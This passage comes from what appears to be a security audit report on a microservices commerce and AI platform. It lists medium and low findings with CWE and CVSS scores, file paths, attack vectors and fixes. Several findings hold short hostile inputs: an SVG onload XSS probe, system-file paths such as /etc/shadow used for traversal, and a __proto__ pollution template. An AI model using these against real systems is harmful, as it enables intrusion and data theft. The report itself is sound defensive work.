  An attacker passes a malformed or expired JWT token in the `Authorization` header to an endpoint where downstream route guards might be misconfigured. The gateway does not reject the request, allowing it to hit downstream services.
- **Potential Impact**:
  Perimeter defense fail-open, shifting authentication enforcement entirely to downstream services.
- **Step-by-Step Production-Grade Remediation Plan**:
  If the incoming request contains an `Authorization` header starting with `Bearer `, any verification failure MUST immediately terminate the request with HTTP 401 Unauthorized:
  ```ts
  return res.status(401).json({ error: 'Invalid or expired authentication token', code: 'INVALID_TOKEN' });
  ```
- **Verification Testing Strategy**:
  Send an HTTP request carrying an invalid `Bearer token` to the gateway; assert HTTP 401 is returned at the gateway ingress.

---

#### SEC-MED-02: Unencrypted Secret Storage via gRPC in Config Service
- **Survey Cross-Reference**: Part 1 — Finding O13 / V11
- **Affected Service & Component**: `services/config-service` (`src/grpc/config.grpc-server.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/config-service/src/grpc/config.grpc-server.ts:163-171`
- **Classification**:
  - **CWE**: CWE-312 (Cleartext Storage of Sensitive Information)
  - **CVSS v3.1**: **6.0 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
- **Root Cause Analysis**:
  In `config.grpc-server.ts`, the `SetConfig` RPC handler accepts `isEncrypted` in `call.request`. However, unlike the HTTP use case (`SetConfigUseCase`), the gRPC server instantiates `ConfigSetting.create(key, { value, isEncrypted })` and saves it directly to the database without calling `CryptoService.encrypt(value)`.
- **Exploit Reproduction & Attack Vectors**:
  An internal microservice calls `SetConfig` over gRPC to store a database password, passing `isEncrypted: true`. The password is saved in plaintext in the PostgreSQL `app_config.settings` table.
- **Potential Impact**:
  Confidential secrets stored in plaintext in the database, visible in backups and database queries.
- **Step-by-Step Production-Grade Remediation Plan**:
  In `config.grpc-server.ts`, check `isEncrypted` before persisting:
  ```ts
  const storedValue = isEncrypted ? CryptoService.encrypt(value) : value;
  ```
- **Verification Testing Strategy**:
  Call `SetConfig` over gRPC with `isEncrypted: true`. Inspect the database row and verify that `value` contains encrypted ciphertext (`v1:...`).

---

#### SEC-MED-03: Insecure Plaintext gRPC Channel Creation across Gateway & Microservices
- **Survey Cross-Reference**: Part 1 — Finding O11 / V12
- **Affected Service & Component**: All microservices and API Gateway (`grpc-gateway.client.ts`, `*.grpc-server.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/api-gateway/src/grpc/grpc-gateway.client.ts:258`
  - `services/iam-service/src/grpc/iam.grpc-server.ts:313`
  - All `*.grpc-server.ts` files across all 14 services
- **Classification**:
  - **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
  - **CVSS v3.1**: **6.5 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
- **Root Cause Analysis**:
  Clients instantiate channels with `grpc.credentials.createInsecure()`, and servers listen with `grpc.ServerCredentials.createInsecure()`. Network packets travel unencrypted across internal network segments.
- **Exploit Reproduction & Attack Vectors**:
  A compromised container or network sniffer captures inter-service traffic, reading bearer tokens and customer data in transit.
- **Potential Impact**:
  Interception of credentials and customer data in transit over internal networks.
- **Step-by-Step Production-Grade Remediation Plan**:
  Support mutual TLS (mTLS) or TLS channel credentials in production via `grpc.credentials.createSsl()` when certificate paths are provided via environment variables (`GRPC_SSL_CA`, `GRPC_SSL_CERT`, `GRPC_SSL_KEY`).
- **Verification Testing Strategy**:
  Verify channel factory initializes TLS credentials when certificate paths are configured in environment variables.

---

#### SEC-MED-04: Non-Constant-Time Secret and Fingerprint Comparisons
- **Survey Cross-Reference**: Part 1 — Finding O12 / V13
- **Affected Service & Component**: `services/api-gateway`, `services/config-service`, `services/organization-service`, `services/iam-service`
- **Exact File Paths & Line Numbers**:
  - `services/api-gateway/src/app.ts:80, 707, 816`
  - `services/config-service/src/shared/presentation/auth.middleware.ts:30`
  - `services/organization-service/src/shared/presentation/auth.middleware.ts:30`
  - `services/iam-service/src/shared/presentation/auth.middleware.ts:37`
- **Classification**:
  - **CWE**: CWE-208 (Observable Timing Discrepancy)
  - **CVSS v3.1**: **5.3 (Medium)** — `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:L/A:N`
- **Root Cause Analysis**:
  Standard JavaScript equality operators (`===` and `!==`) are used to validate `x-internal-secret` and device fingerprints rather than constant-time comparison algorithms.
- **Exploit Reproduction & Attack Vectors**:
  An attacker measures sub-millisecond response latency variations to infer secret bytes one by one.
- **Potential Impact**:
  Side-channel timing recovery of internal secrets or session hashes.
- **Step-by-Step Production-Grade Remediation Plan**:
  Use `crypto.timingSafeEqual` with byte length verification:
  ```ts
  function timingSafeCompare(a: string, b: string): boolean {
    const bufA = Buffer.from(a);
    const bufB = Buffer.from(b);
    if (bufA.length !== bufB.length) return false;
    return crypto.timingSafeEqual(bufA, bufB);
  }
  ```
- **Verification Testing Strategy**:
  Verify that secret validation invokes a timing-safe comparison helper.

---

#### SEC-MED-05: Weak Key Derivation & Secret Key Conflation in CryptoService
- **Survey Cross-Reference**: Part 1 — Finding O14 / V14
- **Affected Service & Component**: Shared across all services (`shared/infrastructure/crypto.service.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/*/src/shared/infrastructure/crypto.service.ts:12-19`
- **Classification**:
  - **CWE**: CWE-326 (Inadequate Encryption Strength), CWE-328 (Use of Weak Hash)
  - **CVSS v3.1**: **5.9 (Medium)** — `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N`
- **Root Cause Analysis**:
  Key derivation uses a single iteration of SHA-256 (`crypto.createHash('sha256').update(rawSecret).digest()`). In addition, the secret cascade reuses `JWT_SECRET` for AES-256 data encryption at rest when `OIDC_ENCRYPTION_KEY` is not set.
- **Exploit Reproduction & Attack Vectors**:
  An attacker who obtains an HMAC token verification secret (`JWT_SECRET`) can decrypt all sensitive configuration settings and stored secrets.
- **Potential Impact**:
  Cross-context key compromise; weak encryption key resilience under low-entropy passwords.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Use HKDF (RFC 5869) or PBKDF2 with dedicated cryptographic salt for AES key derivation.
  2. Disallow falling back to `JWT_SECRET` for data encryption at rest.
- **Verification Testing Strategy**:
  Verify `CryptoService.deriveKey` uses standard HKDF/PBKDF2 and throws if a dedicated encryption secret is missing.

---

#### SEC-MED-06: Overly Permissive CORS Origin Fallback in Part 1 Services
- **Survey Cross-Reference**: Part 1 — Finding O15 / V15
- **Affected Service & Component**: `services/api-gateway`, `services/iam-service`, `services/organization-service`, `services/config-service`
- **Exact File Paths & Line Numbers**:
  - `services/api-gateway/src/app.ts:371`
  - `services/organization-service/src/app.ts:42`
  - `services/config-service/src/app.ts:26`
  - `services/iam-service/src/app.ts`
- **Classification**:
  - **CWE**: CWE-942 (Permissive Cross-origin Resource Sharing Policy)
  - **CVSS v3.1**: **5.4 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:L/A:N`
- **Root Cause Analysis**:
  CORS middleware defaults to wildcard `origin: process.env.CORS_ORIGIN || '*'`.
- **Exploit Reproduction & Attack Vectors**:
  A malicious third-party website induces a user's browser to send cross-origin requests.
- **Potential Impact**:
  Unauthorized cross-origin read access from arbitrary domains.
- **Step-by-Step Production-Grade Remediation Plan**:
  Require explicit origin allowlists in production environments; reject wildcard `*` when credentials or authorization headers are accepted.
- **Verification Testing Strategy**:
  Verify CORS config rejects untrusted cross-origin requests when configured with an explicit allowlist.

---

#### SEC-MED-07: Missing RBAC on Tool Execution and Orchestration in AI Service
- **Survey Cross-Reference**: Part 2 — Finding Obs-AI-4 / VULN-08
- **Affected Service & Component**: `services/ai-service` (`src/presentation/http/ai.routes.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/ai-service/src/presentation/http/ai.routes.ts:43-46`
- **Classification**:
  - **CWE**: CWE-862 (Missing Authorization)
  - **CVSS v3.1**: **6.5 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N`
- **Root Cause Analysis**:
  Endpoints `/tools/call` and `/orchestrate` require only `requireAuth` without role restrictions. Any standard user (`role: 'USER'`) can execute registered MCP tools and trigger automated execution pipelines.
- **Exploit Reproduction & Attack Vectors**:
  A low-privileged user issues a POST request to `/api/v1/ai/tools/call` to invoke internal tools.
- **Potential Impact**:
  Low-privileged users executing sensitive backend automation and querying internal tools.
- **Step-by-Step Production-Grade Remediation Plan**:
  Enforce `requireRole(['ADMIN', 'SUPER_ADMIN'])` or per-tool capability permission checks on `/tools/call` and `/orchestrate`.
- **Verification Testing Strategy**:
  Authenticate as standard user and call `/tools/call`; assert HTTP 403 Forbidden.

---

#### SEC-MED-08: Financial Ledger Record Hard Deletion in Transaction Service
- **Survey Cross-Reference**: Part 2 — Finding Obs-TXN-2 / VULN-09
- **Affected Service & Component**: `services/transaction-service` (`src/application/use-cases/backoffice-transaction.use-cases.ts`, `transaction.routes.ts`, `postgres-transaction.repository.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/transaction-service/src/application/use-cases/backoffice-transaction.use-cases.ts:202-218`
  - `services/transaction-service/src/presentation/http/transaction.routes.ts:21, 30`
  - `services/transaction-service/src/infrastructure/persistence/postgres-transaction.repository.ts:154-158`
- **Classification**:
  - **CWE**: CWE-459 (Incomplete Cleanup)
  - **CVSS v3.1**: **6.2 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:H/A:L`
- **Root Cause Analysis**:
  The route `DELETE /api/v1/transactions/:id` permanently executes a hard SQL `DELETE FROM transactions.transactions`. Financial records, including completed payments, can be permanently deleted.
- **Exploit Reproduction & Attack Vectors**:
  An administrator deletes records of completed transactions to conceal unauthorized payments.
- **Potential Impact**:
  Destruction of financial audit trails, failure of regulatory compliance (SOX, PCI-DSS).
- **Step-by-Step Production-Grade Remediation Plan**:
  Disallow hard deletion of financial transaction records. Replace hard deletion with soft-cancelling (`status = 'CANCELLED'`) strictly for `PENDING` transactions; completed transactions must remain strictly immutable.
- **Verification Testing Strategy**:
  Attempt to execute `DELETE` on a transaction with status `SUCCESS`; assert request is rejected and row remains in database.

---

#### SEC-MED-09: Cross-Tenant Data Contamination via `OR tenant_id = 'default'` in Financial / Commerce Services
- **Survey Cross-Reference**: Part 2 — Finding Obs-TXN-3 / VULN-10
- **Affected Service & Component**: `services/transaction-service`, `services/order-service`, `services/asset-service`, `services/inventory-service`
- **Exact File Paths & Line Numbers**:
  - `services/transaction-service/src/infrastructure/persistence/postgres-transaction.repository.ts:12, 27, 40, 54, 136, 155`
  - `services/order-service/src/infrastructure/persistence/postgres-order.repository.ts:11, 31, 60, 153`
  - `services/asset-service/src/infrastructure/persistence/postgres-asset.repository.ts:11, 38, 65, 141`
- **Classification**:
  - **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
  - **CVSS v3.1**: **6.5 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N`
- **Root Cause Analysis**:
  Repositories include `AND (tenant_id = $2 OR tenant_id = 'default')` in SQL WHERE clauses. Any tenant can view, modify, or delete entities belonging to the default tenant.
- **Exploit Reproduction & Attack Vectors**:
  Tenant A queries orders or transactions and retrieves entities belonging to `tenant_id = 'default'`.
- **Potential Impact**:
  Cross-tenant information exposure and default entity tampering.
- **Step-by-Step Production-Grade Remediation Plan**:
  Remove `OR tenant_id = 'default'` from repository queries. Enforce strict `tenant_id = $1`.
- **Verification Testing Strategy**:
  Verify tenant queries filter strictly on `tenant_id = $1`.

---

#### SEC-MED-10: Path Traversal via Absolute Paths in Asset Storage
- **Survey Cross-Reference**: Part 2 — Finding Obs-AST-1 / VULN-11
- **Affected Service & Component**: `services/asset-service` (`src/presentation/http/asset.controller.ts`, `create-asset.use-case.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/asset-service/src/presentation/http/asset.controller.ts:14-24`
  - `services/asset-service/src/application/commands/create-asset.use-case.ts:20-27`
- **Classification**:
  - **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory / Path Traversal), CWE-73 (External Control of File Name or Path)
  - **CVSS v3.1**: **6.3 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
- **Root Cause Analysis**:
  `storagePathSchema` rejects `..` and null bytes, but permits absolute paths (e.g. `/etc/passwd`) and URI schemes (`file:///`).
- **Exploit Reproduction & Attack Vectors**:
  An attacker registers an asset specifying `storagePath: "/etc/shadow"`. When retrieval or streaming is invoked, the service attempts to read the host system file.
- **Potential Impact**:
  Arbitrary host file read and local file inclusion.
- **Step-by-Step Production-Grade Remediation Plan**:
  Restrict `storagePath` to relative alphanumeric paths and ensure all resolved paths are sandboxed within a configured base storage root directory using `path.resolve`.
- **Verification Testing Strategy**:
  Register an asset with `storagePath: "/etc/passwd"`; assert schema validation error.

---

#### SEC-MED-11: Unrestricted MIME Type Registration & Stored XSS Risk
- **Survey Cross-Reference**: Part 2 — Finding Obs-AST-2 / VULN-12
- **Affected Service & Component**: `services/asset-service` (`src/presentation/http/asset.controller.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/asset-service/src/presentation/http/asset.controller.ts:31`
- **Classification**:
  - **CWE**: CWE-434 (Unrestricted Upload of File with Dangerous Type), CWE-79 (Cross-site Scripting / XSS)
  - **CVSS v3.1**: **6.1 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N`
- **Root Cause Analysis**:
  `mimeType` in `createAssetSchema` accepts arbitrary strings without validation or allowlisting.
- **Exploit Reproduction & Attack Vectors**:
  An attacker registers an SVG file containing embedded JavaScript (`<svg onload="alert(1)">`) with `mimeType: "image/svg+xml"`. When viewed in a browser, the script executes.
- **Potential Impact**:
  Stored XSS against platform users and administrators.
- **Step-by-Step Production-Grade Remediation Plan**:
  Implement an approved MIME type allowlist and enforce `Content-Disposition: attachment` when serving untrusted or scriptable types.
- **Verification Testing Strategy**:
  Submit an asset registration with an unapproved MIME type; assert validation error.

---

#### SEC-MED-12: Unauthenticated gRPC Endpoints & Privileged Role Defaulting
- **Survey Cross-Reference**: Part 2 — Finding Obs-TXN-4, Obs-AI-5 / VULN-13
- **Affected Service & Component**: `services/ai-service`, `services/transaction-service`, `services/order-service`
- **Exact File Paths & Line Numbers**:
  - `services/transaction-service/src/grpc/transaction.grpc-server.ts:137`
  - `services/ai-service/src/grpc/ai.grpc-server.ts:48-243`
- **Classification**:
  - **CWE**: CWE-306 (Missing Authentication for Critical Function), CWE-276 (Incorrect Default Permissions)
  - **CVSS v3.1**: **6.5 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N`
- **Root Cause Analysis**:
  gRPC servers lack authentication interceptors. In `transaction-service`, missing `x-user-role` metadata defaults to `'ADMIN'` (`const role = call.metadata?.get('x-user-role')?.[0]?.toString() || 'ADMIN';`), granting full administrative privileges to unauthenticated internal callers.
- **Exploit Reproduction & Attack Vectors**:
  An internal caller invokes gRPC methods without metadata; the service treats the caller as a platform administrator.
- **Potential Impact**:
  Privilege escalation over gRPC.
- **Step-by-Step Production-Grade Remediation Plan**:
  Add authentication interceptors; default missing role metadata to `'USER'`.
- **Verification Testing Strategy**:
  Invoke a gRPC method without metadata; assert the effective role is `'USER'` or request is rejected.

---

#### SEC-MED-13: Missing Role Authorization on Stock Reservation and Release
- **Survey Cross-Reference**: Part 2 — Finding Obs-INV-2 / VULN-14
- **Affected Service & Component**: `services/inventory-service` (`src/presentation/http/inventory.routes.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/inventory-service/src/presentation/http/inventory.routes.ts:9, 10`
- **Classification**:
  - **CWE**: CWE-285 (Improper Authorization), CWE-400 (Uncontrolled Resource Consumption)
  - **CVSS v3.1**: **6.0 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:H`
- **Root Cause Analysis**:
  `POST /reserve` and `POST /release` require only `requireAuth` without role restrictions. Any standard customer can call `/reserve` to lock up inventory across products without placing orders.
- **Exploit Reproduction & Attack Vectors**:
  A customer calls `/reserve` with all available quantity for a competitor merchant's product, blocking legitimate buyers (Denial of Inventory).
- **Potential Impact**:
  Denial of inventory, loss of merchant revenue.
- **Step-by-Step Production-Grade Remediation Plan**:
  Restrict `/reserve` and `/release` endpoints to verified internal service calls (via shared secret) or require `ADMIN` role.
- **Verification Testing Strategy**:
  Authenticate as standard customer and call `/reserve`; assert HTTP 403 Forbidden.

---

#### SEC-MED-14: Global Product ID Collision & Cross-Tenant Overwrite
- **Survey Cross-Reference**: Part 2 — Finding Obs-INV-3 / VULN-15
- **Affected Service & Component**: `services/inventory-service` (`src/infrastructure/persistence/postgres-inventory.repository.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/inventory-service/src/infrastructure/persistence/postgres-inventory.repository.ts:112, 134`
- **Classification**:
  - **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
  - **CVSS v3.1**: **6.3 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`
- **Root Cause Analysis**:
  In `postgres-inventory.repository.ts`, `save` uses `ON CONFLICT (product_id) DO UPDATE SET tenant_id = EXCLUDED.tenant_id`. Furthermore, `update` queries `WHERE product_id = $1` without checking `tenant_id`. If Tenant B creates a product with an ID matching Tenant A's product, Tenant B overwrites Tenant A's record.
- **Exploit Reproduction & Attack Vectors**:
  Tenant B inserts an inventory record with `productId` matching Tenant A's product; Tenant A's record is overwritten.
- **Potential Impact**:
  Cross-tenant inventory hijacking and data corruption.
- **Step-by-Step Production-Grade Remediation Plan**:
  Use composite key `(product_id, tenant_id)` and scope updates strictly by `tenant_id = $2`.
- **Verification Testing Strategy**:
  Attempt to overwrite a product ID belonging to another tenant; verify operation fails or creates an isolated record.

---

#### SEC-MED-15: Unvalidated Cron Expressions and Arbitrary Job Triggering
- **Survey Cross-Reference**: Part 3 — Finding SEC-08
- **Affected Service & Component**: `services/scheduler-service` (`src/presentation/http/scheduler.controller.ts`, `scheduler.use-cases.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/scheduler-service/src/presentation/http/scheduler.controller.ts:15-18, 24-28`
  - `services/scheduler-service/src/application/use-cases/scheduler.use-cases.ts:76-85`
- **Classification**:
  - **CWE**: CWE-20 (Improper Input Validation), CWE-400 (Uncontrolled Resource Consumption)
  - **CVSS v3.1**: **6.5 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:H`
- **Root Cause Analysis**:
  The schema for creating jobs validates `cronExpression` only as `z.string().min(1)`. It accepts invalid syntax or excessively frequent schedules (e.g. `* * * * * *`).
- **Exploit Reproduction & Attack Vectors**:
  An attacker registers a job with an invalid cron expression or a sub-second schedule, causing worker crashes or resource exhaustion.
- **Potential Impact**:
  Service disruption, CPU and database saturation.
- **Step-by-Step Production-Grade Remediation Plan**:
  Validate `cronExpression` using standard 5-part cron syntax regex and enforce a minimum execution interval.
- **Verification Testing Strategy**:
  Submit an invalid cron string (e.g. `"invalid-cron"`); assert HTTP 400 Bad Request.

---

#### SEC-MED-16: Tenant Parameter Injection / IDOR in Notification Dispatch
- **Survey Cross-Reference**: Part 3 — Finding SEC-09
- **Affected Service & Component**: `services/notification-service` (`src/presentation/http/notification.controller.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/notification-service/src/presentation/http/notification.controller.ts:17, 76`
- **Classification**:
  - **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
  - **CVSS v3.1**: **6.3 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`
- **Root Cause Analysis**:
  The notification send schema permits an optional `tenantId` in the body. In `send`, `validated.tenantId || this.getTenantId(req)` allows the client-supplied body field to override the authenticated tenant context.
- **Exploit Reproduction & Attack Vectors**:
  A user in Tenant A sends an email with `tenantId: "tenant-b"`. The email is sent from Tenant B's branded email sender.
- **Potential Impact**:
  Spoofing communications and sending unauthorized messages on behalf of other tenants.
- **Step-by-Step Production-Grade Remediation Plan**:
  Ignore `validated.tenantId` for non-superadmins; bind `tenantId` strictly to `req.user.tenantId`.
- **Verification Testing Strategy**:
  Non-admin passing a foreign `tenantId` in the body has the request scoped to their own tenant.

---

#### SEC-MED-17: Potential ReDoS & Index Degradation in ILIKE Search Queries
- **Survey Cross-Reference**: Part 3 — Finding SEC-10
- **Affected Service & Component**: `services/search-service` (`src/infrastructure/persistence/postgres-search.repository.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/search-service/src/infrastructure/persistence/postgres-search.repository.ts:40, 84`
- **Classification**:
  - **CWE**: CWE-400 (Uncontrolled Resource Consumption)
  - **CVSS v3.1**: **5.3 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:L`
- **Root Cause Analysis**:
  Search queries interpolate `%${query}%` directly without escaping `%` or `_` SQL wildcard characters or enforcing length bounds.
- **Exploit Reproduction & Attack Vectors**:
  An attacker submits queries with extensive wildcard combinations (e.g. `q=%%%%%%%%%%%%...`), forcing costly sequential scans and CPU spikes.
- **Potential Impact**:
  Database CPU saturation and index lookup degradation.
- **Step-by-Step Production-Grade Remediation Plan**:
  Escape SQL wildcards (`query.replace(/[%_]/g, '\\$&')`) and enforce `z.string().max(100)`.
- **Verification Testing Strategy**:
  Query with `%` wildcards; verify proper wildcard escaping in the repository layer.

---

#### SEC-MED-18: Unsanitized / Unmasked PII & Sensitive Payloads in Audit Details
- **Survey Cross-Reference**: Part 3 — Finding SEC-11
- **Affected Service & Component**: `services/audit-service` (`src/presentation/http/audit.controller.ts`, `audit-event-recorder.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/audit-service/src/presentation/http/audit.controller.ts:19`
  - `services/audit-service/src/presentation/events/audit-event-recorder.ts:39`
- **Classification**:
  - **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
  - **CVSS v3.1**: **5.5 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
- **Root Cause Analysis**:
  Event payloads and request details are stored directly into JSONB without masking passwords, tokens, API keys, or personal identifiable information.
- **Exploit Reproduction & Attack Vectors**:
  An auditor or compromised service inspects audit logs and views plaintext user passwords and authorization tokens.
- **Potential Impact**:
  Plaintext exposure of credentials and PII in audit records.
- **Step-by-Step Production-Grade Remediation Plan**:
  Apply a recursive redaction utility that masks keys matching `/(password|secret|token|authorization|cardNumber|cvv|ssn)/i` with `"[REDACTED]"`.
- **Verification Testing Strategy**:
  Record an event containing a `password` field; assert the persisted record masks the value with `"[REDACTED]"`.

---

### 3.3 Low Risk Vulnerabilities

#### SEC-LOW-01: In-Memory Ephemeral RSA Key Desynchronization Across Microservices
- **Survey Cross-Reference**: Part 1 — Finding O16 / V16
- **Affected Service & Component**: `services/api-gateway`, `services/iam-service` (`src/app.ts`, `jwt-token.service.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/api-gateway/src/app.ts:61-69`
  - `services/iam-service/src/infrastructure/security/jwt-token.service.ts:28-36`
- **Classification**:
  - **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
  - **CVSS v3.1**: **3.7 (Low)** — `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:L/A:L`
- **Root Cause Analysis**:
  When `JWT_PUBLIC_KEY` is not provided, independent processes generate their own in-memory ephemeral RSA key pairs, causing tokens minted by IAM to fail verification at the gateway in multi-process setups.
- **Step-by-Step Production-Grade Remediation Plan**:
  Emit strict startup warnings when ephemeral keys are generated; ensure shared public keys are distributed via JWKS or shared environment variables.
- **Verification Testing Strategy**:
  Ensure shared key configuration takes precedence over ephemeral generation.

---

#### SEC-LOW-02: Unhandled JSON Parse in JWT Segment Decoding
- **Survey Cross-Reference**: Part 1 — Finding O17 / V17
- **Affected Service & Component**: `services/iam-service` (`src/infrastructure/oidc/oidc-crypto.util.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/iam-service/src/infrastructure/oidc/oidc-crypto.util.ts:35-36`
- **Classification**:
  - **CWE**: CWE-754 (Improper Check for Unusual or Exceptional Conditions)
  - **CVSS v3.1**: **3.5 (Low)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L`
- **Root Cause Analysis**:
  Direct `JSON.parse` is called on base64url-decoded JWT segments without a try-catch block, resulting in unhandled exceptions on malformed tokens.
- **Step-by-Step Production-Grade Remediation Plan**:
  Wrap decoding in a safe parser returning a structured Result object.
- **Verification Testing Strategy**:
  Pass malformed base64url strings to the util; assert graceful error handling without process exceptions.

---

#### SEC-LOW-03: In-Memory Rate Limiting State in Multi-Node Gateway Deployments
- **Survey Cross-Reference**: Part 1 — Finding O18 / V18
- **Affected Service & Component**: `services/api-gateway` (`src/shared/presentation/rate-limiter.middleware.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/api-gateway/src/shared/presentation/rate-limiter.middleware.ts`
- **Classification**:
  - **CWE**: CWE-400 (Uncontrolled Resource Consumption)
  - **CVSS v3.1**: **3.5 (Low)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L`
- **Root Cause Analysis**:
  Rate limiting state is tracked in a local JavaScript `Map`. In a multi-node cluster, requests to separate instances multiply allowable limits.
- **Step-by-Step Production-Grade Remediation Plan**:
  Provide an optional Redis-backed distributed rate limiter adapter for multi-node deployments.
- **Verification Testing Strategy**:
  Verify distributed store abstraction exists and works with in-memory fallback.

---

#### SEC-LOW-04: Lack of Inventory Reservation Tracking & Expiration TTL
- **Survey Cross-Reference**: Part 2 — Finding Obs-INV-4 / VULN-16
- **Affected Service & Component**: `services/inventory-service` (`src/grpc/inventory.grpc-server.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/inventory-service/src/grpc/inventory.grpc-server.ts:81-83`
- **Classification**:
  - **CWE**: CWE-400 (Uncontrolled Resource Consumption)
  - **CVSS v3.1**: **3.5 (Low)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:L`
- **Root Cause Analysis**:
  Stock reservations increment aggregate reserved counters without tracking per-order reservation records or expiration timestamps. Abandoned checkouts permanently lock inventory.
- **Step-by-Step Production-Grade Remediation Plan**:
  Implement a `reservations` table with expiration timestamps and a scheduled cleanup job to auto-release expired reservations.
- **Verification Testing Strategy**:
  Verify reservation TTL logic and cleanup mechanism.

---

#### SEC-LOW-05: Weak Cryptographic Key Fallbacks & Plaintext Credential Bypass in AI Service
- **Survey Cross-Reference**: Part 2 — Finding Obs-AI-17 / VULN-17
- **Affected Service & Component**: `services/ai-service` (`src/shared/infrastructure/crypto.service.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/ai-service/src/shared/infrastructure/crypto.service.ts:18, 32`
- **Classification**:
  - **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key), CWE-312 (Cleartext Storage of Sensitive Information)
  - **CVSS v3.1**: **3.7 (Low)** — `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N`
- **Root Cause Analysis**:
  Hardcoded key fallback `'dev-mcp-encryption-secret-key-32-chars'`; credentials not starting with `v1:` are returned as plaintext.
- **Step-by-Step Production-Grade Remediation Plan**:
  Enforce non-empty `MCP_ENCRYPTION_KEY` in production; require all stored credentials to be encrypted.
- **Verification Testing Strategy**:
  Verify encryption key presence check on startup in production.

---

#### SEC-LOW-06: Overly Permissive CORS Default in Commerce & AI Services
- **Survey Cross-Reference**: Part 2 — Finding Obs-AI-18 / VULN-18
- **Affected Service & Component**: `transaction-service`, `order-service`, `inventory-service`, `asset-service`, `ai-service`
- **Exact File Paths & Line Numbers**:
  - `services/*/src/app.ts: cors({ origin: process.env.CORS_ORIGIN || '*' })`
- **Classification**:
  - **CWE**: CWE-942 (Permissive Cross-origin Resource Sharing Policy)
  - **CVSS v3.1**: **3.3 (Low)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N`
- **Root Cause Analysis**:
  Services fall back to wildcard CORS `*` if `CORS_ORIGIN` is not defined.
- **Step-by-Step Production-Grade Remediation Plan**:
  Disallow `*` when credentials or authorization headers are used; configure explicit allowed origin lists.
- **Verification Testing Strategy**:
  Verify CORS rejects unauthorized origins in production mode.

---

#### SEC-LOW-07: Prototype Property Traversal in Orchestration Template Resolution
- **Survey Cross-Reference**: Part 2 — Finding Obs-AI-19 / VULN-19
- **Affected Service & Component**: `services/ai-service` (`src/application/use-cases/mcp-tool-execution.use-cases.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/ai-service/src/application/use-cases/mcp-tool-execution.use-cases.ts:273-275`
- **Classification**:
  - **CWE**: CWE-1321 (Improperly Controlled Modification of Object Prototype Attributes / Prototype Pollution)
  - **CVSS v3.1**: **3.2 (Low)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N`
- **Root Cause Analysis**:
  `getByPath` resolves path expressions during template expansion without filtering out `__proto__`, `constructor`, or `prototype` keys.
- **Step-by-Step Production-Grade Remediation Plan**:
  Explicitly disallow `__proto__`, `constructor`, and `prototype` in path segments.
- **Verification Testing Strategy**:
  Attempt to resolve a template with `{{steps.__proto__.polluted}}`; verify property is ignored.

---

#### SEC-LOW-08: Overly Permissive Wildcard CORS Policy Across Operational Services
- **Survey Cross-Reference**: Part 3 — Finding SEC-12
- **Affected Service & Component**: `notification-service`, `scheduler-service`, `search-service`, `audit-service`
- **Exact File Paths & Line Numbers**:
  - `services/notification-service/src/app.ts:39`
  - `services/scheduler-service/src/app.ts:39`
